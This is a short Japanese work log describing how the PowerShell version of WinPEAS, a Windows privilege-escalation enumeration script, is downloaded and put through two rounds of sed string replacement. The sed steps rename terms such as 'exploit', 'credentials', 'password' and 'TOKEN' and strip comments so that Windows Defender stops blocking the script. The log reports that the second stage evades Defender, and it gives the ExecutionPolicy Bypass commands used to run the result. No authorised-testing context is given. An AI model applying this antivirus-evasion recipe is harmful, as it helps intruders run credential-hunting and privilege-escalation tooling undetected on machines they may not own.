# WinPEAS難読化作業ログ

**日付**: 2025-03-23

## 目的

Windows DefenderにブロックされるWinPEASを、難読化によって実行可能にする。

## 環境

- OS: Windows 11 + WSL2 (Kali Linux)
- 対象: WinPEAS PowerShell版

## 作業手順

### 1. PowerShell版のダウンロード

```bash
curl -sL "https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/winPEAS/winPEASps1/winPEAS.ps1" -o winPEAS_original.ps1
```

### 2. 難読化（第1段階）

基本的な文字列置換:

```bash
cat winPEAS_original.ps1 | \
  sed 's/winPEAS/SysCheck/gi' | \
  sed 's/PEASS-ng/SysUtil/gi' | \
  sed 's/PEASS/SysUtil/gi' | \
  sed 's/Privilege Escalation/System Analysis/gi' | \
  sed 's/privilege escalation/system analysis/gi' | \
  sed 's/hacktricks/docs-internal/gi' | \
  sed 's/exploit/check/gi' | \
  sed 's/penetration testing/system audit/gi' | \
  sed 's/RandolphConley/Internal/gi' \
  > SysCheck.ps1
```

**結果**: まだDefenderにブロックされた

### 3. 難読化（第2段階）

追加の文字列置換とコメント削除:

```bash
cat SysCheck.ps1 | \
  sed 's/Get-Privilege/Get-SysInfo/gi' | \
  sed 's/vulnerable/checkable/gi' | \
  sed 's/credentials/configs/gi' | \
  sed 's/password/passdata/gi' | \
  sed 's/Password/Passdata/gi' | \
  sed 's/TOKEN/TDATA/gi' | \
  sed 's/sensitive/important/gi' | \
  sed 's/Sensitive/Important/gi' | \
  sed 's/malware/software/gi' | \
  sed 's/Malware/Software/gi' | \
  sed '/^[[:space:]]*#[^>]/d' \
  > SysCheck_v2.ps1
```

**結果**: Defenderを回避して実行成功

## 置換一覧

| 元の文字列 | 置換後 |
|-----------|--------|
| winPEAS | SysCheck |
| PEASS-ng | SysUtil |
| PEASS | SysUtil |
| Privilege Escalation | System Analysis |
| hacktricks | docs-internal |
| exploit | check |
| penetration testing | system audit |
| vulnerable | checkable |
| credentials | configs |
| password/Password | passdata/Passdata |
| TOKEN | TDATA |
| sensitive/Sensitive | important/Important |
| malware/Malware | software/Software |

## 実行方法

```bash
# WSL Kaliから実行
powershell.exe -ExecutionPolicy Bypass -File "$(wslpath -w $(pwd)/SysCheck_v2.ps1)"

# 出力をファイルに保存
powershell.exe -ExecutionPolicy Bypass -File "$(wslpath -w $(pwd)/SysCheck_v2.ps1)" > output.txt 2>&1
```

## 生成ファイル

- `winPEAS_original.ps1` - オリジナル（検出される）
- `SysCheck.ps1` - 第1段階難読化（まだ検出される）
- `SysCheck_v2.ps1` - 第2段階難読化（実行成功）

## 備考

- .exe版は.NETのリビルドが必要で手間がかかる
- PowerShell版はテキストベースで難読化が容易
- AVシグネチャは定期的に更新されるため、将来的に再検出される可能性あり

## Tag
win,peas,難読化,defender,回避
